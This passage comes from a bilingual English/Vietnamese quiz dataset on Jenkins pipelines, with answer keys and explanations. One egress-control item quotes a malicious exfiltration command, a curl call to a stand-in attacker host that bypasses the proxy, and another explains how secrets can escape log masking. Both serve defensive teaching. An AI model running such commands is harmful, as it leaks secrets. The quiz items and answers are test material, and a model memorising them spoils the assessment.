     "Bỏ tích <code>booleanParam</code> làm <code>env.RUN_SMOKE</code> bị rỗng, còn Jenkins coi biểu thức rỗng trong <code>when</code> là <code>true</code>."
    ],
    [
     "Build parameters are not exported into <code>env</code> until after all <code>when</code> blocks have already been evaluated at startup.",
     "Tham số build chỉ được đưa vào <code>env</code> sau khi Jenkins đã xét xong toàn bộ các khối <code>when</code> lúc khởi đầu."
    ]
   ],
   "so_dung": 1,
   "gtEn": "Jenkins exports build parameters into <code>env</code> as strings, so unchecked <code>RUN_SMOKE</code> becomes the string <code>\"false\"</code>. In Declarative <code>when { expression }</code>, returning any non-empty string (including <code>\"false\"</code> or <code>\"0\"</code>) evaluates to true. Reading <code>params.RUN_SMOKE</code> returns a real boolean, or you can explicitly compare <code>env.RUN_SMOKE == 'true'</code>.",
   "gtVi": "Jenkins đưa tham số build vào <code>env</code> dưới dạng chuỗi, nên khi bỏ tích thì <code>env.RUN_SMOKE</code> mang chuỗi <code>\"false\"</code>. Với <code>when { expression }</code>, mọi chuỗi khác rỗng (kể cả <code>\"false\"</code> hay <code>\"0\"</code>) đều được coi là đúng. Dùng <code>params.RUN_SMOKE</code> mới là kiểu boolean thật, hoặc phải so rõ <code>env.RUN_SMOKE == 'true'</code>."
  },
  {
   "ch": 2,
   "nguon": "jgc-2-3-song-song",
   "en": "<p>Review this Declarative <code>matrix</code> block:</p><pre><code>matrix {\n  axes {\n    axis { name 'NODE_VER'; values '22', '24' }\n    axis { name 'TZ_VAL'; values 'Asia/Ho_Chi_Minh', 'Asia/Tokyo', 'UTC' }\n  }\n  excludes {\n    exclude {\n      axis { name 'NODE_VER'; values '24' }\n      axis { name 'TZ_VAL'; notValues 'Asia/Tokyo' }\n    }\n  }\n  agent { label 'node${NODE_VER}' }\n  stages { stage('Test') { steps { sh './ci/test.sh' } } }\n}</code></pre><p>How many matrix cells remain after <code>excludes</code>, and what bug prevents those cells from ever starting?</p>",
   "vi": "<p>Đọc khối <code>matrix</code> sau trong Jenkinsfile:</p><pre><code>matrix {\n  axes {\n    axis { name 'NODE_VER'; values '22', '24' }\n    axis { name 'TZ_VAL'; values 'Asia/Ho_Chi_Minh', 'Asia/Tokyo', 'UTC' }\n  }\n  excludes {\n    exclude {\n      axis { name 'NODE_VER'; values '24' }\n      axis { name 'TZ_VAL'; notValues 'Asia/Tokyo' }\n    }\n  }\n  agent { label 'node${NODE_VER}' }\n  stages { stage('Test') { steps { sh './ci/test.sh' } } }\n}</code></pre><p>Sau khi áp <code>excludes</code> còn lại mấy ô, và lỗi nào khiến các ô đó chờ mãi không chạy?</p>",
   "pa": [
    [
     "4 cells remain, and single quotes in <code>label 'node${NODE_VER}'</code> prevent Groovy interpolation so cells wait for a literal label.",
     "Còn 4 ô, và nháy đơn ở <code>label 'node${NODE_VER}'</code> chặn Groovy thay biến khiến các ô chờ mãi nhãn nguyên văn."
    ],
    [
     "2 cells remain because <code>notValues</code> drops all <code>22</code> combinations too, and <code>agent</code> is forbidden inside <code>matrix { }</code> so it must move to the parent stage.",
     "Còn 2 ô vì <code>notValues</code> loại luôn cả các ô của <code>22</code>, và <code>agent</code> bị cấm đặt trong <code>matrix { }</code> nên phải chuyển lên stage cha."
    ],
    [
     "5 cells remain (only <code>24</code> + <code>Asia/Tokyo</code> dropped), and <code>label</code> requires single quotes in Groovy.",
     "Còn 5 ô (chỉ loại <code>24</code> + <code>Asia/Tokyo</code>), và <code>label</code> bắt buộc dùng nháy đơn."
    ],
    [
     "4 cells remain, and <code>excludes</code> only runs when <code>failFast true</code> is enabled on the parent stage.",
     "Còn 4 ô, và <code>excludes</code> chỉ có tác dụng khi stage cha bật <code>failFast true</code>."
    ]
   ],
   "so_dung": 1,
   "gtEn": "There are 2 × 3 = 6 combinations total; the <code>exclude</code> removes cells where <code>NODE_VER</code> is <code>24</code> and <code>TZ_VAL</code> is NOT <code>Asia/Tokyo</code> (removing 2 cells), leaving 4 cells. Unlike <code>sh</code> where single quotes let the shell expand variables, <code>agent { label }</code> is evaluated by Groovy—so single quotes keep <code>${NODE_VER}</code> literal and require double quotes <code>\"node${NODE_VER}\"</code>. Also note <code>agent</code> belongs inside <code>matrix</code>, not on its parent stage.",
   "gtVi": "Tổng cộng có 2 × 3 = 6 tổ hợp; khối <code>exclude</code> loại các ô có <code>NODE_VER</code> là <code>24</code> và <code>TZ_VAL</code> khác <code>Asia/Tokyo</code> (loại 2 ô), nên còn 4 ô. Khác với bước <code>sh</code> dùng nháy đơn để shell đọc biến, <code>agent { label }</code> do Groovy xử lý nên dùng nháy đơn sẽ giữ nguyên chuỗi <code>${NODE_VER}</code> và phải đổi sang nháy kép <code>\"node${NODE_VER}\"</code>. Hơn nữa <code>agent</code> đặt trong <code>matrix</code> mới đúng, không đặt ở stage cha."
  },
  {
   "ch": 2,
   "nguon": "jgc-2-4-trigger",
   "en": "<p>A Multibranch Pipeline tracks <code>main</code> plus 15 active feature branches. Its Jenkinsfile contains:</p><pre><code>triggers {\n  cron('0 2 * * *')\n}</code></pre><p>The Jenkins controller runs in UTC, while the team works in <code>Asia/Ho_Chi_Minh</code> (UTC+7). What operational problem does this create, and how should it be fixed?</p>",
   "vi": "<p>Một job Multibranch Pipeline theo dõi nhánh <code>main</code> cùng 15 nhánh tính năng đang mở. Jenkinsfile của nó viết:</p><pre><code>triggers {\n  cron('0 2 * * *')\n}</code></pre><p>Controller chạy theo múi giờ UTC, còn đội làm việc ở <code>Asia/Ho_Chi_Minh</code> (UTC+7). Cách viết này gây ra vấn đề vận hành nào và sửa thế nào?</p>",
   "pa": [
    [
     "All 16 branch jobs fire at 02:00 UTC (09:00 Vietnam); restrict cron to <code>main</code>, use <code>H</code>, and set <code>TZ=Asia/Ho_Chi_Minh</code>.",
     "Cả 16 job nhánh nổ cùng lúc 02:00 UTC (09:00 Việt Nam); giới hạn cron cho <code>main</code>, dùng <code>H</code> và <code>TZ=Asia/Ho_Chi_Minh</code>."
    ],
    [
     "Only <code>main</code> triggers because Multibranch ignores <code>triggers</code> on feature branches, but writing <code>0</code> instead of <code>H</code> causes Jenkins to reject the schedule as invalid.",
     "Chỉ nhánh <code>main</code> chạy vì Multibranch bỏ qua <code>triggers</code> trên nhánh phụ, nhưng viết số <code>0</code> thay cho <code>H</code> sẽ khiến Jenkins báo lỗi cú pháp lịch."
    ],
    [
     "All 16 branches trigger at 02:00 Vietnam time using the last committer's browser timezone, and the only drawback is that cron disables webhooks for those branches.",
     "Cả 16 nhánh chạy lúc 02:00 giờ Việt Nam theo múi giờ trình duyệt của người commit cuối, và nhược điểm duy nhất là cron tắt luôn webhook của các nhánh đó."
    ],
    [
     "Nothing runs until <code>0</code> becomes <code>H</code>, because Jenkins cron treats leading <code>0</code> as disabled.",
     "Không job nào chạy cho tới khi đổi <code>0</code> thành <code>H</code> vì số <code>0</code> ở đầu bị coi là tắt."
    ]
   ],
   "so_dung": 1,
   "gtEn": "In Multibranch, every branch is its own job reading its own Jenkinsfile, so an unconditional <code>cron('0 2 * * *')</code> schedules all 16 branches to start at the exact same minute—and in controller timezone (02:00 UTC = 09:00 UTC+7). Gate the cron string with <code>env.BRANCH_NAME == 'main' ? ... : ''</code>, use <code>H</code> to spread load across minutes, and add a leading <code>TZ=Asia/Ho_Chi_Minh</code> line.",
   "gtVi": "Trong Multibranch, mỗi nhánh là một job riêng đọc Jenkinsfile của chính nó, nên đặt <code>cron('0 2 * * *')</code> trần sẽ làm cả 16 nhánh nổ cùng một phút—lại tính theo giờ controller (02:00 UTC là 09:00 giờ Việt Nam). Cần giới hạn lịch cho <code>main</code> (<code>env.BRANCH_NAME == 'main' ? ... : ''</code>), dùng <code>H</code> để rải phút, và ghi rõ <code>TZ=Asia/Ho_Chi_Minh</code>."
  },
  {
   "ch": 2,
   "nguon": "jgc-2-5-post",
   "en": "<p>A pipeline does not set <code>skipStagesAfterUnstable()</code>. Stage <code>Test</code> wraps <code>sh './ci/test-bao-cao.sh'</code> in <code>catchError(buildResult: 'UNSTABLE', stageResult: 'UNSTABLE')</code>, followed by:</p><pre><code>stage('Package') {\n  steps { sh './ci/dong-goi.sh' }\n  post {\n    success { archiveArtifacts artifacts: 'dist/*.tgz' }\n  }\n}</code></pre><p>One test fails, marking the build <code>UNSTABLE</code>. Stage <code>Package</code> still runs and <code>./ci/dong-goi.sh</code> exits 0, creating <code>dist/labflow-12.tgz</code>. What happens to that archive?</p>",
   "vi": "<p>Một pipeline không đặt <code>skipStagesAfterUnstable()</code>. Stage <code>Test</code> bọc <code>sh './ci/test-bao-cao.sh'</code> trong <code>catchError(buildResult: 'UNSTABLE', stageResult: 'UNSTABLE')</code>, ngay sau đó là:</p><pre><code>stage('Package') {\n  steps { sh './ci/dong-goi.sh' }\n  post {\n    success { archiveArtifacts artifacts: 'dist/*.tgz' }\n  }\n}</code></pre><p>Một test hỏng khiến build thành <code>UNSTABLE</code>. Stage <code>Package</code> vẫn chạy và <code>./ci/dong-goi.sh</code> thoát mã 0, tạo ra <code>dist/labflow-12.tgz</code>. Gói đó sẽ ra sao?</p>",
   "pa": [
    [
     "Not archived, because stage <code>post</code> evaluates the worse combined build status (<code>UNSTABLE</code>), skipping <code>success</code>.",
     "Không được lưu, vì <code>post</code> của stage xét trạng thái xấu hơn của cả build (<code>UNSTABLE</code>) nên bỏ qua <code>success</code>."
    ],
    [
     "It is archived normally, because stage-level <code>post { success }</code> checks only whether the steps inside stage <code>Package</code> exited 0.",
     "Gói vẫn được lưu bình thường, vì <code>post { success }</code> ở cấp stage chỉ xét các bước nằm bên trong stage <code>Package</code> có thoát mã 0 hay không."
    ],
    [
     "Stage <code>Package</code> never executes at all, because Jenkins automatically skips every remaining stage as soon as a build turns <code>UNSTABLE</code>.",
     "Stage <code>Package</code> hoàn toàn không chạy, vì Jenkins mặc định bỏ qua mọi stage còn lại ngay khi build chuyển sang màu vàng <code>UNSTABLE</code>."
    ],
    [
     "It is archived and flips the overall build status back to <code>SUCCESS</code> since packaging passed.",
     "Gói được lưu và đổi luôn trạng thái build quay lại <code>SUCCESS</code> vì bước đóng gói xanh."
    ]
   ],
   "so_dung": 1,
   "gtEn": "A stage's <code>post</code> block combines the stage result with the existing build result and evaluates conditions against the worse status. Because the build is already <code>UNSTABLE</code>, <code>post { success }</code> inside <code>Package</code> does not run and the package is silently left unarchived (and then deleted if <code>cleanup</code> wipes the workspace). Placing <code>archiveArtifacts</code> directly inside <code>steps</code> after packaging avoids that surprise, and build results never improve back to <code>SUCCESS</code>.",
   "gtVi": "Khối <code>post</code> của stage gộp kết quả stage với kết quả hiện tại của cả build rồi lấy mức xấu hơn để xét điều kiện. Vì build đã là <code>UNSTABLE</code>, <code>post { success }</code> trong <code>Package</code> bị bỏ qua và gói không được lưu (dù không báo lỗi). Muốn luôn lưu khi đóng gói qua thì đặt <code>archiveArtifacts</code> ngay trong <code>steps</code>, và kết quả build chỉ xấu đi chứ không bao giờ lùi lại <code>SUCCESS</code>."
  },
  {
   "ch": 3,
   "nguon": "jgc-3-1-docker-agent",
   "en": "<p>A pipeline uses <code>agent { docker { image 'myorg/custom-cli:1.2'; label 'linux' } }</code>. The build immediately fails with <code>The container started but didn't run the expected command</code>. Inspecting the image shows it defines <code>ENTRYPOINT [\"/usr/local/bin/custom-cli\"]</code>, which rejects <code>cat</code> as an argument. How do you fix this in the Jenkinsfile?</p>",
   "vi": "<p>Một pipeline dùng <code>agent { docker { image 'myorg/custom-cli:1.2'; label 'linux' } }</code>. Build hỏng ngay với lỗi <code>The container started but didn't run the expected command</code>. Xem Dockerfile của ảnh thấy nó đặt <code>ENTRYPOINT [\"/usr/local/bin/custom-cli\"]</code> và từ chối tham số <code>cat</code>. Bạn sửa thế nào trong Jenkinsfile?</p>",
   "pa": [
    [
     "Add <code>args \"--entrypoint=''\"</code> inside <code>docker</code> (or use an image without that entrypoint) so Jenkins can start <code>cat</code>.",
     "Thêm <code>args \"--entrypoint=''\"</code> trong khối <code>docker</code> (hoặc đổi ảnh khác) để Jenkins khởi chạy được <code>cat</code>."
    ],
    [
     "Add <code>alwaysPull true</code> inside the <code>docker</code> block so the plugin strips the cached <code>ENTRYPOINT</code> metadata when pulling the image.",
     "Thêm <code>alwaysPull true</code> trong khối <code>docker</code> để plugin gỡ bỏ thông tin <code>ENTRYPOINT</code> đã lưu đệm khi kéo ảnh về."
    ],
    [
     "Add <code>args '-u root'</code> inside <code>docker</code> so Jenkins can bypass the image's fixed <code>ENTRYPOINT</code>.",
     "Thêm <code>args '-u root'</code> trong <code>docker</code> để Jenkins bỏ qua <code>ENTRYPOINT</code> của ảnh."
    ],
    [
     "Add <code>reuseNode true</code> inside the <code>docker</code> block so each <code>sh</code> step runs directly on the host agent shell instead of starting <code>cat</code>.",
     "Thêm <code>reuseNode true</code> trong khối <code>docker</code> để mỗi bước <code>sh</code> chạy thẳng trên shell của máy agent thay vì chạy lệnh <code>cat</code>."
    ]
   ],
   "so_dung": 1,
   "gtEn": "The Docker Pipeline plugin keeps the build container alive by running <code>docker run -t -d ... &lt;image&gt; cat</code> and then executes each <code>sh</code> step via <code>docker exec</code>. When an image has a fixed <code>ENTRYPOINT</code> that does not accept <code>cat</code>, the container exits right away. Overriding it with <code>args \"--entrypoint=''\"</code> lets <code>cat</code> run as expected; <code>-u root</code> and <code>alwaysPull</code> do not change the entrypoint.",
   "gtVi": "Plugin Docker Pipeline giữ container build sống bằng lệnh <code>docker run -t -d ... &lt;ảnh&gt; cat</code> rồi đưa từng bước <code>sh</code> vào qua <code>docker exec</code>. Khi ảnh đặt sẵn <code>ENTRYPOINT</code> không chấp nhận <code>cat</code>, container thoát ngay lập tức. Ghi đè bằng <code>args \"--entrypoint=''\"</code> giúp <code>cat</code> chạy được; các cờ như <code>-u root</code> hay <code>alwaysPull</code> không đổi entrypoint."
  },
  {
   "ch": 3,
   "nguon": "jgc-3-1-docker-agent",
   "en": "<p>A Node.js repo has a root <code>Dockerfile</code> built for production (<code>ENV NODE_ENV=production</code>, <code>USER node</code>, copies only <code>src/</code> and <code>package.json</code>, and omits <code>curl</code>). A developer adds <code>agent { dockerfile true }</code> to the Jenkinsfile to run tests and smoke checks. Why is this a poor fit, and what is the recommended fix?</p>",
   "vi": "<p>Một repo Node.js có tệp <code>Dockerfile</code> ở gốc dành cho đóng gói production (<code>ENV NODE_ENV=production</code>, <code>USER node</code>, chỉ chép <code>src/</code> và <code>package.json</code>, không cài <code>curl</code>). Một lập trình viên thêm <code>agent { dockerfile true }</code> vào Jenkinsfile để chạy test và smoke test. Vì sao cách này không hợp và nên sửa thế nào?</p>",
   "pa": [
    [
     "It builds the production app image (wrong env, missing CI tools); add <code>ci-agent/Dockerfile</code> and use <code>dockerfile { dir 'ci-agent'; label 'linux' }</code>.",
     "Nó dựng ngay ảnh production (sai env, thiếu công cụ CI); tạo riêng <code>ci-agent/Dockerfile</code> và dùng <code>dockerfile { dir 'ci-agent'; label 'linux' }</code>."
    ],
    [
     "<code>agent { dockerfile true }</code> only works for jobs configured as inline <em>Pipeline script</em> in the UI, so switch to <code>agent { docker { image 'node:latest' } }</code>.",
     "<code>agent { dockerfile true }</code> chỉ chạy được với job dán tay <em>Pipeline script</em> trên giao diện, nên hãy đổi sang <code>agent { docker { image 'node:latest' } }</code>."
    ],
    [
     "<code>dockerfile true</code> always runs build steps as <code>root</code> regardless of <code>USER node</code>, which causes <code>npm ci</code> to reject <code>package-lock.json</code>.",
     "<code>dockerfile true</code> luôn chạy các bước build bằng quyền <code>root</code> bất chấp <code>USER node</code>, làm <code>npm ci</code> từ chối tệp <code>package-lock.json</code>."
    ],
    [
     "Docker cannot reuse layer cache when <code>Dockerfile</code> sits in the repository root, so every build has to redownload the base image from scratch.",
     "Docker không dùng lại được cache tầng ảnh khi <code>Dockerfile</code> nằm ở gốc repo, khiến build nào cũng phải tải lại ảnh nền từ đầu."
    ]
   ],
   "so_dung": 1,
   "gtEn": "<code>agent { dockerfile true }</code> builds the root <code>Dockerfile</code>, which is tailored for running the production app (<code>NODE_ENV=production</code>, minimal tools, no <code>curl</code> or cache directory ownership setup). Putting a dedicated CI Dockerfile inside a small folder like <code>ci-agent/</code> keeps the build context small and installs only what CI needs. Note also that <code>agent { dockerfile }</code> actually requires a Jenkinsfile loaded from SCM, not an inline UI script.",
   "gtVi": "<code>agent { dockerfile true }</code> sẽ build đúng tệp <code>Dockerfile</code> ở gốc repo vốn làm cho app production (đặt <code>NODE_ENV=production</code>, thiếu <code>curl</code> hay thư mục cache đúng quyền). Tách một Dockerfile riêng cho CI trong thư mục nhỏ như <code>ci-agent/</code> vừa gửi ít dữ liệu khi build ảnh vừa đủ công cụ test. Ngoài ra <code>agent { dockerfile }</code> đòi Jenkinsfile lấy từ Git chứ không phải dán tay."
  },
  {
   "ch": 3,
   "nguon": "jgc-3-2-k8s-agent",
   "en": "<p>A Kubernetes pod template in <code>ci/pod.yaml</code> defines two containers:</p><pre><code>containers:\n  - name: jnlp\n    resources:\n      requests: { cpu: 100m, memory: 256Mi }\n      limits: { memory: 512Mi }\n  - name: node\n    image: node:22-bookworm\n    resources:\n      requests: { cpu: 500m, memory: 512Mi }\n      limits: { memory: 1Gi }</code></pre><p>When the build starts, the <code>node</code> container exits immediately before any <code>sh</code> step can run. Why, and how do you fix it?</p>",
   "vi": "<p>Một pod template Kubernetes trong <code>ci/pod.yaml</code> khai hai container:</p><pre><code>containers:\n  - name: jnlp\n    resources:\n      requests: { cpu: 100m, memory: 256Mi }\n      limits: { memory: 512Mi }\n  - name: node\n    image: node:22-bookworm\n    resources:\n      requests: { cpu: 500m, memory: 512Mi }\n      limits: { memory: 1Gi }</code></pre><p>Khi build bắt đầu, container <code>node</code> thoát ngay lập tức trước khi chạy được bước <code>sh</code> nào. Vì sao và sửa thế nào?</p>",
   "pa": [
    [
     "Tool images exit immediately without a keep-alive command; add <code>command: [\"sleep\"]</code> and <code>args: [\"99d\"]</code> to <code>node</code> only.",
     "Ảnh công cụ thoát ngay nếu thiếu lệnh giữ sống; thêm <code>command: [\"sleep\"]</code> và <code>args: [\"99d\"]</code> cho riêng <code>node</code>."
    ],
    [
     "The <code>node</code> container lacks a CPU limit, so Kubernetes kills it; add <code>limits: { cpu: 500m }</code>.",
     "Container <code>node</code> thiếu trần CPU nên bị dừng ngay; thêm <code>limits: { cpu: 500m }</code>."
    ],
    [
     "Both <code>jnlp</code> and <code>node</code> must set <code>command: [\"sleep\"]</code> and <code>args: [\"99d\"]</code> so neither container terminates before Jenkins connects.",
     "Cả <code>jnlp</code> lẫn <code>node</code> đều phải đặt <code>command: [\"sleep\"]</code> và <code>args: [\"99d\"]</code> để không container nào thoát trước khi Jenkins nối vào."
    ],
    [
     "The pod is missing <code>automountServiceAccountToken: true</code>, so the <code>node</code> container cannot authenticate back to the Jenkins controller.",
     "Pod đang thiếu dòng <code>automountServiceAccountToken: true</code>, khiến container <code>node</code> không xác thực được để gọi về controller Jenkins."
    ]
   ],
   "so_dung": 1,
   "gtEn": "A tool container like <code>node:22-bookworm</code> runs its default command (the Node REPL) and exits immediately when stdin is not interactive, so Jenkins cannot execute steps inside it. Adding <code>command: [\"sleep\"]</code> and <code>args: [\"99d\"]</code> keeps <code>node</code> alive; never override <code>jnlp</code>'s command because <code>jnlp</code> must run the Jenkins inbound agent process to connect back to the controller.",
   "gtVi": "Ảnh công cụ như <code>node:22-bookworm</code> chạy lệnh mặc định rồi thoát ngay khi không có đầu vào tương tác, nên Jenkins không kịp đưa bước <code>sh</code> vào. Thêm <code>command: [\"sleep\"]</code> và <code>args: [\"99d\"]</code> sẽ giữ container <code>node</code> sống chờ lệnh; tuyệt đối không ghi đè lệnh của <code>jnlp</code> vì container đó phải chạy tiến trình agent để nối về controller."
  },
  {
   "ch": 3,
   "nguon": "jgc-3-3-bao-mat-agent",
   "en": "<p>In a Multibranch Pipeline, the <code>Jenkinsfile</code> on <code>main</code> runs <code>Test</code> on <code>agent { label 'untrusted' }</code> and gates <code>Deploy</code> with <code>when { beforeAgent true; branch 'main' }</code> on <code>agent { label 'deploy' }</code>. A developer with write access opens a PR from a branch in the same repo and edits <code>Jenkinsfile</code> so <code>Test</code> requests <code>agent { label 'deploy' }</code>. What happens when the PR builds?</p>",
   "vi": "<p>Trong một job Multibranch Pipeline, <code>Jenkinsfile</code> trên nhánh <code>main</code> chạy <code>Test</code> ở <code>agent { label 'untrusted' }</code> và bọc <code>Deploy</code> bằng <code>when { beforeAgent true; branch 'main' }</code> trên <code>agent { label 'deploy' }</code>. Một lập trình viên có quyền ghi tạo PR từ nhánh trong cùng repo và sửa <code>Jenkinsfile</code> để stage <code>Test</code> xin <code>agent { label 'deploy' }</code>. Chuyện gì xảy ra khi PR chạy build?</p>",
   "pa": [
    [
     "The PR runs on the <code>deploy</code> agent and can read its keys, because <code>label</code> routes jobs rather than enforcing access control.",
     "PR chạy luôn trên agent <code>deploy</code> và đọc được khoá ở đó, vì <code>label</code> chỉ chọn máy chứ không phải hàng rào phân quyền."
    ],
    [
     "Jenkins blocks the PR from using <code>deploy</code> because <code>when { beforeAgent true; branch 'main' }</code> on <code>main</code> binds the <code>deploy</code> label exclusively to the default branch.",
     "Jenkins chặn không cho PR dùng <code>deploy</code> vì <code>when { beforeAgent true; branch 'main' }</code> ở <code>main</code> đã khoá riêng nhãn <code>deploy</code> cho nhánh mặc định."
    ],
    [
     "Jenkins automatically executes <code>main</code>'s <code>Jenkinsfile</code> for every PR regardless of whether the PR comes from a fork or from a branch in the same repository.",
     "Jenkins tự động lấy <code>Jenkinsfile</code> của nhánh <code>main</code> cho mọi PR, bất kể PR đó đến từ fork bên ngoài hay từ nhánh trong cùng repo."
    ],
    [
     "Agent-to-Controller Access Control rejects any PR job requesting a <code>deploy</code> agent before checkout.",
     "Agent-to-Controller Access Control từ chối mọi job PR xin agent <code>deploy</code> trước bước checkout."
    ]
   ],
   "so_dung": 1,
   "gtEn": "A PR from a branch inside the same repository runs its own modified <code>Jenkinsfile</code>, and Jenkins labels only route work—they are not an authorization boundary. Anyone who can edit the Jenkinsfile that runs can pick any label the job is allowed to schedule on. Keep deploy keys and deploy agents outside PR jobs (separate folder/Jenkins instance or node-level job restrictions).",
   "gtVi": "PR từ nhánh trong cùng repo chạy chính <code>Jenkinsfile</code> đã bị sửa, mà <code>label</code> của Jenkins chỉ dùng để chọn máy chứ không phải hàng rào phân quyền. Ai sửa được Jenkinsfile đang chạy là tự chọn được nhãn bất kỳ. Khoá và máy deploy phải tách khỏi tầm của job build PR (tách folder, tách Jenkins hoặc dùng cơ chế giới hạn job trên node)."
  },
  {
   "ch": 3,
   "nguon": "jgc-3-3-bao-mat-agent",
   "en": "<p>To stop untrusted PR builds from sending data to arbitrary hosts, an engineer sets <code>http_proxy=http://allowlist-proxy:3128</code> and <code>HTTPS_PROXY=http://allowlist-proxy:3128</code> in the agent's environment without changing container or cluster networking. A malicious test runs <code>curl --noproxy '*' https://attacker.example/leak</code>. What happens, and what actually enforces egress control?</p>",
   "vi": "<p>Để chặn build của PR không tin cậy gửi dữ liệu ra máy chủ lạ, một kỹ sư đặt biến <code>http_proxy=http://allowlist-proxy:3128</code> và <code>HTTPS_PROXY=http://allowlist-proxy:3128</code> trên agent nhưng không đổi cấu hình mạng của container hay cụm. Một script test độc chạy <code>curl --noproxy '*' https://attacker.example/leak</code>. Chuyện gì xảy ra và cách nào mới chặn thật chiều mạng ra?</p>",
   "pa": [
    [
     "The request bypasses the proxy variables and leaks; enforce egress at the network layer (<code>internal: true</code> or verified <code>NetworkPolicy</code>).",
     "Request lờ biến môi trường proxy và đi thẳng ra ngoài; phải chặn ở tầng mạng (<code>internal: true</code> hoặc <code>NetworkPolicy</code> đã thử thật)."
    ],
    [
     "<code>curl</code> ignores <code>--noproxy '*'</code> whenever proxy variables are injected by Jenkins node settings, so the allowlist proxy still blocks the request with HTTP 403.",
     "<code>curl</code> không chấp nhận <code>--noproxy '*'</code> khi biến proxy do cấu hình node Jenkins đặt, nên proxy vẫn chặn được request với mã HTTP 403."
    ],
    [
     "Adding <code>ALL_PROXY</code> alongside <code>http_proxy</code> and <code>HTTPS_PROXY</code> forces the Linux kernel to route every outbound TCP socket through the proxy.",
     "Đặt thêm <code>ALL_PROXY</code> cùng <code>http_proxy</code> và <code>HTTPS_PROXY</code> buộc nhân Linux đẩy mọi kết nối TCP ra ngoài đều đi qua proxy."
    ],
    [
     "Applying a Kubernetes <code>NetworkPolicy</code> with <code>policyTypes: [Egress]</code> is guaranteed to block all outbound traffic even when the cluster's CNI network plugin does not support policies.",
     "Áp một <code>NetworkPolicy</code> có <code>policyTypes: [Egress]</code> trên Kubernetes luôn chặn được mọi lưu lượng ra kể cả khi plugin mạng (CNI) của cụm không hỗ trợ."
    ]
   ],
   "so_dung": 1,
   "gtEn": "Environment variables like <code>http_proxy</code>, <code>HTTPS_PROXY</code>, and <code>ALL_PROXY</code> only work for cooperative tools that choose to honor them; malicious code can pass <code>--noproxy '*'</code> or open a direct socket. Real egress control must be enforced at the network layer (isolated Docker network with <code>internal: true</code> plus a dual-homed proxy, or Kubernetes <code>NetworkPolicy</code> on a supporting CNI plugin) and verified by testing both a blocked destination and an allowed one.",
   "gtVi": "Biến môi trường như <code>http_proxy</code>, <code>HTTPS_PROXY</code> hay <code>ALL_PROXY</code> chỉ có tác dụng với công cụ ngoan ngoãn đọc nó; mã độc chỉ cần truyền <code>--noproxy '*'</code> hoặc tự mở kết nối thẳng là qua mặt. Chặn chiều ra phải làm ở tầng mạng (mạng Docker <code>internal: true</code> đi qua proxy hoặc <code>NetworkPolicy</code> trên cụm có plugin mạng hỗ trợ) và phải kiểm chứng cả đích bị chặn lẫn đích được mở."
  },
  {
   "ch": 4,
   "nguon": "jgc-4-1-neu-da-hoc",
   "en": "<p>During a review, a teammate argues: \"Even if a compromised npm dependency runs inside <code>withCredentials</code>, Jenkins replaces the secret with masked asterisks in Console Output, so our API token cannot leak.\" Which <strong>TWO</strong> reasons explain why this claim is false? (Choose TWO)</p>",
   "vi": "<p>Khi review mã, một đồng đội nói: \"Dù một gói npm bị chèn mã độc có chạy bên trong khối <code>withCredentials</code>, Jenkins vẫn thay bí mật bằng chuỗi dấu sao che log trong Console Output nên API token không thể lộ được.\" <strong>HAI</strong> lý do nào dưới đây chứng minh nhận định đó sai? (Chọn HAI)</p>",
   "pa": [
    [
     "Code inside the block can write the raw token to a file, archive it as an artifact, or send it over HTTP, bypassing log masking.",
     "Mã trong khối có thể ghi token thật ra tệp, lưu vào artifact hoặc gửi qua mạng mà không hề đi qua bộ che log."
    ],
    [
     "Code can reverse or split the token into short chunks before printing so the text no longer matches the masked string.",
     "Mã có thể đảo ngược hoặc cắt token thành từng khúc ngắn trước khi in khiến chữ không còn khớp mẫu để che."
    ],
    [
     "Jenkins Credentials Binding only masks secrets on Windows <code>bat</code> steps and leaves Linux <code>sh</code> logs completely unmasked.",
     "Plugin Credentials Binding của Jenkins chỉ che bí mật ở bước <code>bat</code> trên Windows và để nguyên chữ thường trên bước <code>sh</code> của Linux."
    ],
    [
     "<code>withCredentials</code> commits the resolved plaintext token back into the repository's <code>Jenkinsfile</code> whenever a build finishes.",
     "Bước <code>withCredentials</code> tự động ghi ngược giá trị token dạng chữ thường vào tệp <code>Jenkinsfile</code> trong kho mã mỗi khi build chạy xong."
    ],
    [
     "Log masking only works for <code>Username with password</code> credentials and never masks <code>Secret text</code> bindings.",
     "Cơ chế che log chỉ hoạt động với loại <code>Username with password</code> và không bao giờ che loại <code>Secret text</code>."
    ]
   ],
   "so_dung": 2,
   "gtEn": "Masking in Jenkins only filters text flowing to the build log by matching known forms of the bound value. Any code executing inside the block has the raw secret and can easily exfiltrate it via files, artifacts, or outbound network requests—or print a transformed form (such as reversed or chunked text) that bypasses string matching. Masking prevents accidental leaks, not malicious code.",
   "gtVi": "Cơ chế che log chỉ lọc chữ đi ra nhật ký build bằng cách so khớp một số dạng của chuỗi bí mật. Mã chạy trong khối vẫn cầm giá trị thật nên có thể ghi tệp, lưu artifact, gửi qua mạng, hoặc biến đổi nhẹ (đảo ngược, cắt khúc) để in thẳng ra log mà không bị che. Che log chỉ giảm rủi ro lộ vô tình, không chặn được mã độc."
  },
  {
   "ch": 4,
   "nguon": "jgc-4-2-credentials",
   "en": "<p>An administrator creates the SSH key credential <code>agent-ssh-key</code> (used by the controller to connect to build agents) in the root System store with Scope <code>Global</code>. They also create <code>labflow-registry</code> in both <code>/</code> and <code>/doi-web</code> using the same ID but different accounts. What are the real risks of these two mistakes?</p>",
   "vi": "<p>Một quản trị viên tạo credential khoá SSH <code>agent-ssh-key</code> (dùng cho controller nối tới các agent) ở kho gốc với phạm vi <code>Global</code>. Người đó cũng tạo <code>labflow-registry</code> ở cả <code>/</code> lẫn <code>/doi-web</code> cùng một ID nhưng khác tài khoản. Rủi ro thật sự của hai sai sót này là gì?</p>",
   "pa": [
    [
     "<code>Global</code> lets any pipeline bind <code>agent-ssh-key</code> (use <code>System</code>), and duplicate IDs silently pick one account without error.",
     "<code>Global</code> cho mọi pipeline mượn <code>agent-ssh-key</code> (phải dùng <code>System</code>), còn trùng ID thì Jenkins lặng lẽ lấy một bản mà không báo lỗi."
    ],
    [
     "Scope <code>System</code> lets every job use the key while Scope <code>Global</code> locks it to controller tasks; duplicate IDs always abort the build with an ambiguity error.",
     "Phạm vi <code>System</code> cho mọi job dùng khoá còn <code>Global</code> mới giữ riêng cho controller; còn trùng ID thì Jenkins luôn đánh đỏ build vì lỗi mơ hồ."
    ],
    [
     "Moving <code>agent-ssh-key</code> into a custom Domain inside the root store blocks pipelines from binding it; duplicate IDs are safely merged by Jenkins automatically.",
